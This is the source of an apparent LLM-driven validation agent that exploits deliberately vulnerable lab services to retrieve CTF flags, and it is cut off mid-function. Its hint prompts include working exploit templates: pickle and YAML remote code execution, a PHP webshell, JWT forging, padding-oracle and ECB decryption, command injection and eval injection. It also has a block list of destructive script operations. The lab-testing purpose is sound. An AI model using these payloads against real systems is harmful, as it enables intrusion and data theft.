"""
hacker_agent.py — Phase 4: Lightweight White-Box Validation Agent

A drop-in replacement for strix_validator.py. This agent:
  1. Reads ALL source files in the lab workspace to understand the code
  2. Identifies the vulnerability mechanism from the code itself
  3. Crafts a targeted exploit against the live service
  4. Confirms the flag can be retrieved

Loop-protection:
  - Hard ceiling of MAX_VALIDATOR_ITERATIONS (default 15) tool steps
  - Max 3 exploit attempts before graceful abort
  - Overall wall-clock timeout (default 120s)

Returns the same dict format as strix_validator so orchestrator.py is unaffected.
"""

import json
import logging
import os
import re
import sys
import time
import subprocess
import uuid
from pathlib import Path
from typing import Optional

from llm.client import call_llm, wait_for_ollama, unload_ollama_model, probe_llm, _is_ollama
from config import VALIDATOR_MODEL

logger = logging.getLogger(__name__)

# ── Configuration ────────────────────────────────────────────────────────────

MAX_VALIDATOR_ITERATIONS = int(os.getenv("VALIDATOR_MAX_ITERATIONS", "20"))
VALIDATOR_TIMEOUT = int(os.getenv("VALIDATOR_TIMEOUT", "600"))
MAX_EXPLOIT_ATTEMPTS = 12


# ── Validation Strategy ─────────────────────────────────────────────────────
# Strategy is derived dynamically from context keywords in _classify_validation_strategy().
#   standard  - default HackerAgent loop (works for sqli, xss, cmdi, ssrf, etc.)
#   guided    - loop + category-specific exploitation hints

# Category-specific exploitation hints with concrete exploit templates
GUIDED_HINTS = {
    "deserialization": (
        "== GUIDED HINTS (deserialization) ==\n"
        "- Look for pickle.loads(), yaml.load(), json.loads() with custom decoders, or unserialize()\n"
        "- Check if user input reaches any deserialization sink\n"
        "- Use run_exploit_script with this template:\n"
        "```\n"
        "import pickle, base64, requests, os\n"
        "class Exploit:\n"
        "    def __reduce__(self):\n"
        "        return (os.system, ('cat /flag.txt > /tmp/flag_out',))\n"
        "payload = base64.b64encode(pickle.dumps(Exploit())).decode()\n"
        "r = requests.post('SERVICE_URL/endpoint', data={'data': payload})\n"
        "print(r.text)\n"
        "```\n"
        "- For YAML: !!python/object/apply:os.system ['cat /flag.txt']\n"
        "- For PHP: O:... serialized object injection\n"
    ),
    "prototype_pollution": (
        "== GUIDED HINTS (prototype pollution) ==\n"
        "- Look for deep merge / recursive assign / lodash.merge on user input\n"
        "- Try: {\"__proto__\":{\"isAdmin\":true}} in JSON body\n"
        "- Try: {\"constructor\":{\"prototype\":{\"isAdmin\":true}}}\n"
        "- Pollution target is usually an authorization check or template variable\n"
        "- After polluting, access the admin/flag endpoint\n"
    ),
    "jwt_auth": (
        "== GUIDED HINTS (JWT) ==\n"
        "- Use run_exploit_script for token forging (do NOT rely on PyJWT library):\n"
        "```\n"
        "import requests, json, hmac, hashlib, base64\n"
        "def b64url(data): return base64.urlsafe_b64encode(data).rstrip(b'=')\n"
        "# Alg:none attack\n"
        "header = b64url(json.dumps({'alg':'none','typ':'JWT'}).encode())\n"
        "payload = b64url(json.dumps({'username':'admin','role':'admin'}).encode())\n"
        "token = header.decode() + '.' + payload.decode() + '.'\n"
        "r = requests.get('SERVICE_URL/admin', headers={'Authorization': f'Bearer {token}'})\n"
        "print('ALG_NONE:', r.status_code, r.text[:500])\n"
        "# HS256 with weak secret\n"
        "for secret in ['secret','password','123456','admin','key']:\n"
        "    h = b64url(json.dumps({'alg':'HS256','typ':'JWT'}).encode())\n"
        "    p = b64url(json.dumps({'username':'admin','role':'admin'}).encode())\n"
        "    sig = b64url(hmac.new(secret.encode(), h+b'.'+p, hashlib.sha256).digest())\n"
        "    t = h.decode()+'.'+p.decode()+'.'+sig.decode()\n"
        "    r = requests.get('SERVICE_URL/admin', headers={'Authorization': f'Bearer {t}'})\n"
        "    if r.status_code == 200: print(f'WEAK_SECRET({secret}):', r.text[:500]); break\n"
        "```\n"
    ),
    "type_juggling": (
        "== GUIDED HINTS (type juggling) ==\n"
        "- PHP: Send 0 or true instead of string for password comparison (== vs ===)\n"
        "- Node.js: Send array [] or object {} where string expected\n"
        "- Try: {\"password\": 0}, {\"password\": true}, {\"password\": []}\n"
        "- Look for loose equality checks in auth/login routes\n"
    ),
    "weak_crypto": (
        "== GUIDED HINTS (weak crypto) ==\n"
        "- Use run_exploit_script for hash cracking:\n"
        "```\n"
        "import hashlib, requests\n"
        "# Get the hash from the app\n"
        "r = requests.get('SERVICE_URL/endpoint')\n"
        "target_hash = 'HASH_FROM_RESPONSE'\n"
        "# Try common passwords\n"
        "wordlist = ['admin','password','123456','secret','flag','root','test','letmein']\n"
        "for word in wordlist:\n"
        "    if hashlib.md5(word.encode()).hexdigest() == target_hash:\n"
        "        print(f'Cracked: {word}')\n"
        "        break\n"
        "    if hashlib.sha1(word.encode()).hexdigest() == target_hash:\n"
        "        print(f'Cracked: {word}')\n"
        "        break\n"
        "```\n"
    ),
    "mass_assignment": (
        "== GUIDED HINTS (mass assignment) ==\n"
        "- Add extra fields to registration/update JSON: isAdmin, role, is_staff\n"
        "- Try: {\"username\":\"test\",\"password\":\"test\",\"role\":\"admin\"}\n"
        "- Look for Object.assign(), spread operator, or direct req.body usage\n"
        "- After escalating, access admin-only endpoints\n"
    ),
    "broken_session": (
        "== GUIDED HINTS (broken session) ==\n"
        "- Use run_exploit_script for session analysis:\n"
        "```\n"
        "import requests, base64\n"
        "s = requests.Session()\n"
        "# Login as normal user\n"
        "s.post('SERVICE_URL/login', json={'username':'user','password':'user'})\n"
        "token = s.cookies.get('session') or s.cookies.get('token')\n"
        "print(f'Token: {token}')\n"
        "# Try base64 decode\n"
        "try: print(f'Decoded: {base64.b64decode(token)}')\n"
        "except: pass\n"
        "# Try sequential: if token is numeric, try token-1, token+1\n"
        "```\n"
    ),
    "graphql_introspection": (
        "== GUIDED HINTS (GraphQL) ==\n"
        "- Send introspection query: {__schema{types{name,fields{name}}}}\n"
        "- Look for hidden queries/mutations (flag, admin, secret)\n"
        "- Try query batching to bypass rate limits\n"
        "- Check for IDOR in GraphQL arguments (user ID enumeration)\n"
    ),
    "cors_misconfig": (
        "== GUIDED HINTS (CORS) ==\n"
        "- Send Origin: http://evil.com and check Access-Control-Allow-Origin\n"
        "- Check if credentials are allowed with wildcard origin\n"
        "- Look for /api/me or /api/profile endpoints leaking data\n"
        "- Use run_exploit_script to simulate cross-origin request\n"
    ),
    "race_condition": (
        "== GUIDED HINTS (race condition) ==\n"
        "- Use run_exploit_script with threading:\n"
        "```\n"
        "import requests, threading\n"
        "results = []\n"
        "def send():\n"
        "    s = requests.Session()\n"
        "    # Login first if needed\n"
        "    s.post('SERVICE_URL/login', json={'username':'user','password':'user'})\n"
        "    r = s.post('SERVICE_URL/withdraw', json={'amount': 100})\n"
        "    results.append(r.text)\n"
        "threads = [threading.Thread(target=send) for _ in range(20)]\n"
        "for t in threads: t.start()\n"
        "for t in threads: t.join()\n"
        "for r in results: print(r)\n"
        "```\n"
    ),
    "file_upload": (
        "== GUIDED HINTS (file upload) ==\n"
        "- Use http_request with file_content and file_name params for multipart upload\n"
        "- Try uploading a PHP webshell: file_content='<?php system(\"cat /flag.txt\"); ?>' file_name='shell.php'\n"
        "- Try bypass extensions: .php5, .phtml, .php.jpg, .php%00.jpg\n"
        "- Try uploading to writable dirs then accessing via URL\n"
        "- For Python/Node: try uploading a template file that gets rendered\n"
    ),
    "ssrf": (
        "== GUIDED HINTS (SSRF) ==\n"
        "- Check for URL/fetch parameters and try internal service URLs\n"
        "- Use docker_ps to discover container names, then docker_inspect for IPs\n"
        "- Try: http://redis:6379, http://internal:PORT, http://mongo:27017\n"
        "- For multi-container labs: docker_exec on internal containers to verify flag placement\n"
        "- Try file:// and gopher:// protocols if the app uses urllib/curl\n"
    ),

    # ── Crypto / Network TCP hints ────────────────────────────────────────────

    "crypto_rsa_small_e": (
        "== GUIDED HINTS (RSA small-e / cube root) ==\n"
        "- Read server.py to find the port and output format\n"
        "- Use run_exploit_script with socket to connect and receive n, e, c\n"
        "- Attack: since e=3 and flag^3 < n (no padding), compute integer cube root of c\n"
        "```python\n"
        "import socket, gmpy2\n"
        "HOST, PORT = 'localhost', SERVICE_PORT\n"
        "conn = socket.create_connection((HOST, PORT))\n"
        "data = conn.recv(4096).decode()\n"
        "print('Server says:', data)\n"
        "n = int(next(l.split('=')[1].strip() for l in data.splitlines() if 'n =' in l or l.startswith('n=')))\n"
        "c = int(next(l.split('=')[1].strip() for l in data.splitlines() if 'c =' in l or l.startswith('c=')))\n"
        "m, exact = gmpy2.iroot(c, 3)\n"
        "flag = m.to_bytes((m.bit_length()+7)//8, 'big').decode(errors='replace')\n"
        "print('Flag:', flag)\n"
        "```\n"
    ),
    "crypto_rsa_common_modulus": (
        "== GUIDED HINTS (RSA common modulus) ==\n"
        "- Read server.py to find port and data format\n"
        "- Connect via socket, receive n, e1, e2, c1, c2\n"
        "- Attack: extended GCD on (e1, e2), then combine c1^a * c2^b mod n\n"
        "```python\n"
        "import socket\n"
        "from Crypto.Util.number import inverse\n"
        "def ext_gcd(a, b):\n"
        "    if b == 0: return a, 1, 0\n"
        "    g, x, y = ext_gcd(b, a%b)\n"
        "    return g, y, x-(a//b)*y\n"
        "HOST, PORT = 'localhost', SERVICE_PORT\n"
        "conn = socket.create_connection((HOST, PORT))\n"
        "data = conn.recv(4096).decode()\n"
        "vals = {}\n"
        "for line in data.splitlines():\n"
        "    if '=' in line:\n"
        "        k, v = line.split('=', 1)\n"
        "        try: vals[k.strip()] = int(v.strip())\n"
        "        except: pass\n"
        "n, e1, e2 = vals['n'], vals['e1'], vals['e2']\n"
        "c1, c2 = vals['c1'], vals['c2']\n"
        "_, a, b = ext_gcd(e1, e2)\n"
        "x = pow(c1, a, n) if a > 0 else pow(inverse(c1, n), -a, n)\n"
        "y = pow(c2, b, n) if b > 0 else pow(inverse(c2, n), -b, n)\n"
        "m = (x * y) % n\n"
        "print(m.to_bytes((m.bit_length()+7)//8, 'big').decode(errors='replace'))\n"
        "```\n"
    ),
    "crypto_xor_repeating_key": (
        "== GUIDED HINTS (XOR repeating key) ==\n"
        "- Read server.py to find port and output format\n"
        "- Connect, receive ciphertext hex and key length hint\n"
        "- Known-plaintext attack: CTF flags start with 'CTF{' — XOR first bytes to get key start\n"
        "```python\n"
        "import socket\n"
        "HOST, PORT = 'localhost', SERVICE_PORT\n"
        "conn = socket.create_connection((HOST, PORT))\n"
        "data = conn.recv(4096).decode()\n"
        "print(data)\n"
        "# Parse hex ciphertext and key length\n"
        "ct_hex = next(l.split(':')[1].strip() for l in data.splitlines() if 'Ciphertext' in l or 'ciphertext' in l)\n"
        "key_len = int(next(l.split(':')[1].strip() for l in data.splitlines() if 'Key length' in l or 'key length' in l))\n"
        "ct = bytes.fromhex(ct_hex)\n"
        "known = b'CTF{'\n"
        "key = bytearray()\n"
        "for i in range(key_len):\n"
        "    if i < len(known):\n"
        "        key.append(ct[i] ^ known[i])\n"
        "    else:\n"
        "        # Brute force remaining key bytes using printable chars\n"
        "        best = max(range(256), key=lambda b: sum(32<=ct[j]^b<127 for j in range(i, len(ct), key_len)))\n"
        "        key.append(best)\n"
        "pt = bytes(b ^ key[i % key_len] for i, b in enumerate(ct))\n"
        "print(pt.decode(errors='replace'))\n"
        "```\n"
    ),
    "crypto_ecb_byte_at_a_time": (
        "== GUIDED HINTS (AES-ECB byte-at-a-time oracle) ==\n"
        "- Read server.py: find the port, block size (usually 16), and input format\n"
        "- Interactive oracle: send hex-encoded bytes, receive hex-encoded ciphertext\n"
        "- Detect block size by increasing input length and watching output size\n"
        "- Extract flag byte by byte: fill block with known bytes, brute all 256 values\n"
        "```python\n"
        "import socket\n"
        "def query(conn, plaintext_hex):\n"
        "    conn.sendall((plaintext_hex + '\\n').encode())\n"
        "    return bytes.fromhex(conn.recv(4096).decode().strip())\n"
        "HOST, PORT = 'localhost', SERVICE_PORT\n"
        "conn = socket.create_connection((HOST, PORT))\n"
        "conn.recv(4096)  # banner\n"
        "conn.recv(4096)  # prompt\n"
        "flag = b''\n"
        "block_size = 16\n"
        "for i in range(64):  # try up to 64 flag bytes\n"
        "    pad = b'A' * (block_size - 1 - (i % block_size))\n"
        "    target_block = i // block_size\n"
        "    target = query(conn, pad.hex())[target_block*block_size:(target_block+1)*block_size]\n"
        "    found = False\n"
        "    for b in range(256):\n"
        "        test = pad + flag + bytes([b])\n"
        "        ct = query(conn, test.hex())[target_block*block_size:(target_block+1)*block_size]\n"
        "        if ct == target:\n"
        "            flag += bytes([b])\n"
        "            print(f'Found byte {i}: {chr(b)} -> {flag}')\n"
        "            found = True\n"
        "            break\n"
        "    if not found: break\n"
        "print('Flag:', flag.decode(errors='replace'))\n"
        "```\n"
    ),
    "crypto_cbc_padding_oracle": (
        "== GUIDED HINTS (AES-CBC padding oracle) ==\n"
        "- Read server.py: find the port and token/oracle format\n"
        "- Connect: receive base64-encoded IV+ciphertext token\n"
        "- Oracle: send base64 ciphertext, receives VALID_PADDING or INVALID_PADDING\n"
        "- Use pwntools or manual bit-flipping to decrypt block by block\n"
        "```python\n"
        "import socket, base64\n"
        "def oracle(conn, ct_b64):\n"
        "    conn.sendall((ct_b64 + '\\n').encode())\n"
        "    resp = conn.recv(256).decode().strip()\n"
        "    return resp == 'VALID_PADDING'\n"
        "HOST, PORT = 'localhost', SERVICE_PORT\n"
        "conn = socket.create_connection((HOST, PORT))\n"
        "data = conn.recv(4096).decode()\n"
        "token_b64 = next(l.split(':', 1)[1].strip() for l in data.splitlines() if 'token' in l.lower() or 'Encrypted' in l)\n"
        "ct = base64.b64decode(token_b64)\n"
        "iv, ciphertext = ct[:16], ct[16:]\n"
        "plaintext = b''\n"
        "blocks = [ciphertext[i:i+16] for i in range(0, len(ciphertext), 16)]\n"
        "prev = iv\n"
        "for block in blocks:\n"
        "    intermediate = bytearray(16)\n"
        "    for byte_pos in range(15, -1, -1):\n"
        "        pad_val = 16 - byte_pos\n"
        "        for guess in range(256):\n"
        "            modified_prev = bytearray(prev)\n"
        "            modified_prev[byte_pos] = guess\n"
        "            for k in range(byte_pos+1, 16):\n"
        "                modified_prev[k] = intermediate[k] ^ pad_val\n"
        "            test_ct = base64.b64encode(bytes(modified_prev) + block).decode()\n"
        "            if oracle(conn, test_ct):\n"
        "                intermediate[byte_pos] = guess ^ pad_val\n"
        "                break\n"
        "    plaintext += bytes(a ^ b for a, b in zip(intermediate, prev))\n"
        "    prev = block\n"
        "from Crypto.Util.Padding import unpad\n"
        "print(unpad(plaintext, 16).decode(errors='replace'))\n"
        "```\n"
    ),
    "crypto_hash_length_extension": (
        "== GUIDED HINTS (hash length extension) ==\n"
        "- Read server.py: find port, hash algorithm (MD5/SHA1), secret key length\n"
        "- Connect: receive original message (hex) and its MAC\n"
        "- Use hlextend library or manual struct padding to forge a new MAC\n"
        "```python\n"
        "import socket, struct, hashlib\n"
        "HOST, PORT = 'localhost', SERVICE_PORT\n"
        "conn = socket.create_connection((HOST, PORT))\n"
        "data = conn.recv(4096).decode()\n"
        "print(data)\n"
        "msg_hex = next(l.split(':')[1].strip() for l in data.splitlines() if 'Message' in l)\n"
        "mac = next(l.split(':')[1].strip() for l in data.splitlines() if 'MAC' in l)\n"
        "key_len = int(next(l.split(':')[1].strip() for l in data.splitlines() if 'key length' in l.lower()))\n"
        "original = bytes.fromhex(msg_hex)\n"
        "# Compute MD5 padding for (key + original)\n"
        "total_len = key_len + len(original)\n"
        "padding = b'\\x80' + b'\\x00' * ((55 - total_len) % 64) + struct.pack('<Q', total_len * 8)\n"
        "appended = b'&action=admin'\n"
        "forged_msg = original + padding + appended\n"
        "# Resume MD5 from the known MAC state\n"
        "h = hashlib.md5()\n"
        "h._length = (key_len + len(original) + len(padding)) // 64  # set processed blocks\n"
        "# For a simpler approach: use hlextend library if installed\n"
        "# import hlextend; h2 = hlextend.new('md5'); new_msg, new_mac = h2.extend(appended, original, key_len, mac)\n"
        "conn.sendall((forged_msg.hex() + ' ' + mac + '\\n').encode())\n"
        "print(conn.recv(4096).decode())\n"
        "```\n"
        "- TIP: Install hlextend for the cleanest solution: pip install hlextend\n"
    ),
    "network_tcp_service": (
        "== GUIDED HINTS (TCP service / command injection) ==\n"
        "- Read server.py: find the port, protocol commands, and the vulnerable command\n"
        "- Connect with socket, send the vulnerable command with shell injection payload\n"
        "```python\n"
        "import socket\n"
        "HOST, PORT = 'localhost', SERVICE_PORT\n"
        "conn = socket.create_connection((HOST, PORT))\n"
        "print(conn.recv(4096).decode())  # banner + commands\n"
        "# Try command injection in the vulnerable command\n"
        "conn.sendall(b'ping 127.0.0.1; cat /tmp/flag.txt\\n')\n"
        "print(conn.recv(4096).decode())\n"
        "# Or for eval-based: try sending Python code\n"
        "conn.sendall(b'eval __import__(\"os\").popen(\"cat /tmp/flag.txt\").read()\\n')\n"
        "print(conn.recv(4096).decode())\n"
        "```\n"
        "- After reading server.py, adapt the command name and injection syntax to the actual implementation\n"
    ),
    "network_protocol_exploit": (
        "== GUIDED HINTS (protocol auth bypass) ==\n"
        "- Read server.py: find port, available commands, and auth state logic\n"
        "- Try the privileged command (GET_FLAG, READ_FLAG, etc.) BEFORE authenticating\n"
        "- Try AUTH with empty/null/special values that might default to True\n"
        "```python\n"
        "import socket\n"
        "HOST, PORT = 'localhost', SERVICE_PORT\n"
        "conn = socket.create_connection((HOST, PORT))\n"
        "banner = conn.recv(4096).decode()\n"
        "print('Banner:', banner)\n"
        "# Try 1: send privileged command before AUTH\n"
        "conn.sendall(b'GET_FLAG\\n')\n"
        "resp = conn.recv(4096).decode()\n"
        "print('Before auth:', resp)\n"
        "if 'CTF{' in resp: print('Flag:', resp)\n"
        "# Try 2: AUTH with empty password\n"
        "conn.sendall(b'AUTH\\n')\n"
        "resp = conn.recv(4096).decode()\n"
        "print('Empty AUTH:', resp)\n"
        "conn.sendall(b'GET_FLAG\\n')\n"
        "print(conn.recv(4096).decode())\n"
        "```\n"
        "- Adapt command names to what server.py actually uses\n"
    ),
}


def _is_tcp_lab(spec: dict) -> bool:
    """Return True if this lab uses a raw TCP socket server (not HTTP)."""
    vuln_type = (spec.get("vuln_type") or "").lower()
    category = (spec.get("category") or "").lower()
    framework = (spec.get("framework") or "").lower()
    return (
        framework == "python_script"
        or category in ("crypto", "network")
        or vuln_type.startswith("crypto_")
        or vuln_type.startswith("network_tcp")
        or vuln_type.startswith("network_protocol")
    )


def _classify_validation_strategy(spec: dict) -> str:
    """Determine the best validation strategy for this lab.

    Derives strategy from context keywords instead of vuln_type mapping.
    Returns one of: 'standard', 'guided', 'tcp'.
    """
    if _is_tcp_lab(spec):
        return "tcp"

    context = spec.get("context", {})
    if isinstance(context, dict):
        # Check for guided categories via keyword matching
        category = (context.get("vuln_category", "") or "").lower()
        summary = (context.get("vuln_summary", "") or "").lower()
        combined = f"{category} {summary}"

        guided_keywords = [
            "deserialization", "prototype pollution", "jwt",
            "type juggling", "weak crypto", "mass assignment",
            "broken session", "graphql", "cors", "race condition",
            "file upload", "ssrf",
        ]
        if any(kw in combined for kw in guided_keywords):
            return "guided"

    # Default: standard validation
    return "standard"


# ── Validator Tools ──────────────────────────────────────────────────────────

def _tool_list_files(workspace_dir: str, path: str = ".") -> str:
    """List files in the lab workspace directory."""
    target = Path(workspace_dir) / path
    if not target.exists():
        return f"ERROR: Path '{target}' does not exist."
    try:
        entries = []
        for item in sorted(target.iterdir()):
            if item.name.startswith(".") or item.name == "__pycache__":
                continue
            kind = "DIR" if item.is_dir() else f"FILE ({item.stat().st_size} bytes)"
            entries.append(f"  {kind}  {item.name}")
        return f"Contents of {path}/:\n" + "\n".join(entries) if entries else f"{path}/ is empty."
    except Exception as e:
        return f"ERROR listing '{path}': {e}"


# Files that must never be read directly (must be stolen via network exploit)
_BLOCKED_FILES = {"flag.txt", "flag", ".flag", "secret.txt", "secret"}

def _tool_read_file(workspace_dir: str, path: str) -> str:
    """Read source file contents from the lab workspace."""
    # Block direct reading of flag/secret files — agent must steal via network
    filename = Path(path).name.lower()
    if filename in _BLOCKED_FILES:
        return (
            f"ACCESS DENIED: You cannot read '{path}' directly. "
            "The flag must be stolen by exploiting the live service over the network. "
            "Use http_request or run_exploit_script to trigger the vulnerability and retrieve it remotely."
        )
    target = Path(workspace_dir) / path
    if not target.exists():
        return f"ERROR: File '{path}' does not exist."
    if not target.is_file():
        return f"ERROR: '{path}' is not a file."
    try:
        content = target.read_text(encoding="utf-8", errors="ignore")
        # Cap at 8000 chars to avoid blowing up context
        if len(content) > 8000:
            return content[:8000] + f"\n... [truncated, {len(content)} total chars]"
        return content
    except Exception as e:
        return f"ERROR reading '{path}': {e}"


def _strip_response_noise(body: str) -> str:
    """Strip CSS, scripts, <head>, and HTML boilerplate to save tokens.
    Works for HTML, React bundles, and any web framework output."""
    # Remove <style>...</style> blocks
    body = re.sub(r'<style[^>]*>.*?</style>', '', body, flags=re.DOTALL | re.IGNORECASE)
    # Remove <script>...</script> blocks
    body = re.sub(r'<script[^>]*>.*?</script>', '', body, flags=re.DOTALL | re.IGNORECASE)
    # Remove <head>...</head> (meta tags, link tags, etc.)
    body = re.sub(r'<head[^>]*>.*?</head>', '', body, flags=re.DOTALL | re.IGNORECASE)
    # Remove HTML comments
    body = re.sub(r'<!--.*?-->', '', body, flags=re.DOTALL)
    # Remove SVG blocks (React/Next.js icons)
    body = re.sub(r'<svg[^>]*>.*?</svg>', '[SVG]', body, flags=re.DOTALL | re.IGNORECASE)
    # Strip ALL HTML tags but keep inner text
    body = re.sub(r'<[^>]+>', ' ', body)
    # Decode common HTML entities
    body = body.replace('&amp;', '&').replace('&lt;', '<').replace('&gt;', '>') \
                .replace('&#39;', "'").replace('&quot;', '"').replace('&nbsp;', ' ')
    # Collapse excessive whitespace / newlines
    body = re.sub(r'\n\s*\n', '\n', body)
    body = re.sub(r'  +', ' ', body)
    return body.strip()


# Track ETags to detect duplicate responses
_response_etag_cache: dict[str, int] = {}

# Session for cookie persistence across requests within one validation run
_validator_session = None

def _reset_validator_session():
    """Reset the session at the start of each validation run."""
    global _validator_session
    import requests as req
    _validator_session = req.Session()

def _get_validator_session():
    global _validator_session
    if _validator_session is None:
        _reset_validator_session()
    return _validator_session


def _tool_http_request(url: str, method: str = "GET",
                       payload: str = "", headers: str = "",
                       content_type: str = "application/json",
                       file_content: str = "", file_name: str = "",
                       use_session: bool = True) -> str:
    """Send an HTTP request against the live lab service.
    Supports multipart file uploads via file_content/file_name.
    Uses persistent session for cookie handling across requests."""
    import requests as req
    method = method.upper()
    hdrs = {}
    if headers:
        for h in headers.split("|"):
            h = h.strip()
            if ":" in h:
                k, v = h.split(":", 1)
                hdrs[k.strip()] = v.strip()
    try:
        session = _get_validator_session() if use_session else req
        kwargs = {"method": method, "url": url, "headers": hdrs, "timeout": 10, "allow_redirects": True}

        # Multipart file upload
        if file_content and file_name:
            kwargs["files"] = {"file": (file_name, file_content.encode("utf-8"))}
            if payload:
                try:
                    kwargs["data"] = json.loads(payload)
                except json.JSONDecodeError:
                    kwargs["data"] = {"data": payload}
        elif payload and method in ("POST", "PUT", "PATCH"):
            if content_type == "application/json":
                hdrs.setdefault("Content-Type", content_type)
                try:
                    kwargs["json"] = json.loads(payload)
                except json.JSONDecodeError:
                    kwargs["data"] = payload
            else:
                hdrs.setdefault("Content-Type", content_type)
                kwargs["data"] = payload
        else:
            if not file_content:
                hdrs.setdefault("Content-Type", content_type)

        kwargs["headers"] = hdrs
        resp = session.request(**kwargs)

        # Response deduplication: if ETag matches a previous response, skip body
        etag = resp.headers.get('ETag', '')
        if etag and etag in _response_etag_cache:
            _response_etag_cache[etag] += 1
            return (
                f"HTTP {resp.status_code} (same response as before, ETag repeated "
                f"{_response_etag_cache[etag]}x). Try a DIFFERENT endpoint or payload."
            )
        if etag:
            _response_etag_cache[etag] = 1

        body = resp.text[:8000]
        # Strip HTML/JS/CSS noise to save tokens
        ct = resp.headers.get('Content-Type', '')
        if 'html' in ct or 'javascript' in ct or body.strip().startswith('<'):
            body = _strip_response_noise(body)
        # Final cap after stripping
        if len(body) > 3000:
            body = body[:3000] + '\n... [truncated]'
        # Minimize headers — only keep useful ones
        useful_headers = {k: v for k, v in resp.headers.items()
                          if k.lower() in ('content-type', 'location', 'set-cookie',
                                           'www-authenticate', 'x-powered-by')}
        return f"HTTP {resp.status_code}\nHeaders: {useful_headers}\nBody:\n{body}"
    except req.exceptions.ConnectionError:
        return f"ERROR: Could not connect to {url}"
    except req.exceptions.Timeout:
        return f"ERROR: Request timed out - {url}"
    except Exception as e:
        return f"ERROR: {type(e).__name__}: {e}"


def _tool_run_python(script: str, workspace_dir: str, timeout: int = 15) -> str:
    """Run a Python exploit script via subprocess as a fallback when sandbox is unavailable.
    Filesystem access is restricted to the workspace directory."""
    # Security: block dangerous operations
    BLOCKED_PATTERNS = [
        "shutil.rmtree", "os.remove", "os.unlink", "os.rmdir",
        "subprocess.call(['rm", 'subprocess.call(["rm',
        "open('/etc", 'open("/etc', "open('C:\\", 'open("C:\\',
        "__import__('os').system('rm",
    ]
    for blocked in BLOCKED_PATTERNS:
        if blocked in script:
            return f"ERROR: Blocked operation detected: {blocked}"
    # Block path traversal
    if ".." in script and ("open(" in script or "Path(" in script):
        return "ERROR: Path traversal (..) is not allowed in exploit scripts."

    script_name = f"_exploit_{uuid.uuid4().hex[:6]}.py"
    script_path = Path(workspace_dir) / script_name
    try:
        script_path.write_text(script, encoding="utf-8")
        python_cmd = ["python3", str(script_path)] if sys.platform != "win32" else ["python", str(script_path)]
        result = subprocess.run(
            python_cmd,
            capture_output=True, text=True, timeout=timeout,
            cwd=workspace_dir,
        )
        output = (result.stdout + result.stderr).strip()
        if len(output) > 3000:
            output = output[:3000] + "\n... [truncated]"
        return output if output else "(no output)"
    except subprocess.TimeoutExpired:
        return f"ERROR: Script timed out after {timeout}s"
    except Exception as e:
        return f"ERROR running script: {e}"
    finally:
        script_path.unlink(missing_ok=True)


def _tool_run_exploit_script(script: str, workspace_dir: str, sandbox=None) -> str:
    """Run a Python exploit script. Tries sandbox first, falls back to subprocess."""
    # Try sandbox first (runs inside container with full tooling)
    if sandbox and getattr(sandbox, "is_running", False):
        script_name = f"exploit_{uuid.uuid4().hex[:6]}.py"
        host_path = Path(workspace_dir) / script_name
        try:
            host_path.write_text(script, encoding="utf-8")
            result = sandbox.execute_bash(f"python3 /workspace/{script_name}", timeout=15)
            host_path.unlink(missing_ok=True)
            if len(result) > 3000:
                result = result[:3000] + "\n... [truncated]"
            return result or "(no output)"
        except Exception as e:
            host_path.unlink(missing_ok=True)
            logger.warning(f"[Hacker Agent] Sandbox script failed, trying subprocess fallback: {e}")

    # Fallback: run via subprocess on engine host
    logger.info("[Hacker Agent] Using subprocess fallback for exploit script")
    return _tool_run_python(script, workspace_dir)


def _tool_search_web(query: str) -> str:
    """Search the web for exploits or payloads using DuckDuckGo."""
    import requests as req
    import re
    try:
        url = "https://lite.duckduckgo.com/lite/"
        headers = {"User-Agent": "Mozilla/5.0 (Windows NT 10.0; rv:102.0) Gecko/20100101 Firefox/102.0"}
        data = {"q": query}
        resp = req.post(url, headers=headers, data=data, timeout=10)
        
        if resp.status_code != 200:
            return f"ERROR: Search returned {resp.status_code}"
            
        snippets = re.findall(r'<td class=\'result-snippet\'[^>]*>(.*?)</td>', resp.text, re.DOTALL)
        if not snippets:
            return f"No results found for '{query}'"
            
        results = []
        for idx, snippet in enumerate(snippets[:3]):
            clean = re.sub(r'<[^>]+>', '', snippet).strip()
            results.append(f"Result {idx+1}:\n{clean}")
            
        return "\n\n".join(results)
    except Exception as e:
        return f"ERROR: Web search failed: {e}"


# ── Tool Registry ────────────────────────────────────────────────────────────

VALIDATOR_TOOLS = {
    "list_files": {
        "description": "list_files(path: str = '.') — List files/dirs in the lab workspace. Use '.' for root.",
        "params": ["path"],
    },
    "read_file": {
        "description": "read_file(path: str) — Read a source file from the lab workspace. Provide path relative to workspace root.",
        "params": ["path"],
    },
    "http_request": {
        "description": (
            "http_request(url: str, method: str = 'GET', payload: str = '', "
            "headers: str = '', content_type: str = 'application/json', "
            "file_content: str = '', file_name: str = '') — "
            "Send HTTP request to the live lab service. Cookies persist across calls automatically. "
            "For file uploads: set file_content and file_name (multipart/form-data). "
            "Headers format: 'Key1: Value1 | Key2: Value2'."
        ),
        "params": ["url", "method", "payload", "headers", "content_type", "file_content", "file_name"],
    },
    "run_exploit_script": {
        "description": (
            "run_exploit_script(script: str) — Run a short Python3 exploit script. "
            "Tries sandbox container first, falls back to subprocess. "
            "The script should print results to stdout. Keep scripts under 50 lines. "
            "You have access to: requests, hashlib, hmac, base64, json, threading, socket. "
            "Use this for JWT forging, race conditions, hash cracking, binary payloads, etc."
        ),
        "params": ["script"],
    },
    "docker_exec": {
        "description": (
            "docker_exec(container: str, cmd: str) — Run a shell command inside a running lab container. "
            "Use to inspect internal state: 'redis-cli GET key', 'env', 'cat /etc/hosts', "
            "'curl http://internal-service:port', 'ls /app'. "
            "Container names typically match docker-compose service names."
        ),
        "params": ["container", "cmd"],
    },
    "docker_logs": {
        "description": "docker_logs(container: str, tail: int = 50) — Get recent log output from a lab container. Useful for debugging runtime issues.",
        "params": ["container", "tail"],
    },
    "docker_ps": {
        "description": "docker_ps(filter_name: str = '') — List running containers. Shows name, status, and port mappings. Use to discover container names.",
        "params": ["filter_name"],
    },
    "docker_inspect": {
        "description": "docker_inspect(container: str) — Get container IP address, exposed ports, and network info.",
        "params": ["container"],
    },
    "search_web": {
        "description": "search_web(query: str) — Search the web for vulnerabilities, payload examples, or CVE details. Returns text snippets.",
        "params": ["query"],
    },
}


def _get_tool_descriptions() -> str:
    lines = ["AVAILABLE TOOLS:"]
    for name, info in VALIDATOR_TOOLS.items():
        lines.append(f"  {info['description']}")
    lines.append("\n[Special]")
    lines.append("  PASS(summary: str) — The vulnerability exists and is exploitable. Call this when you have confirmed the flag.")
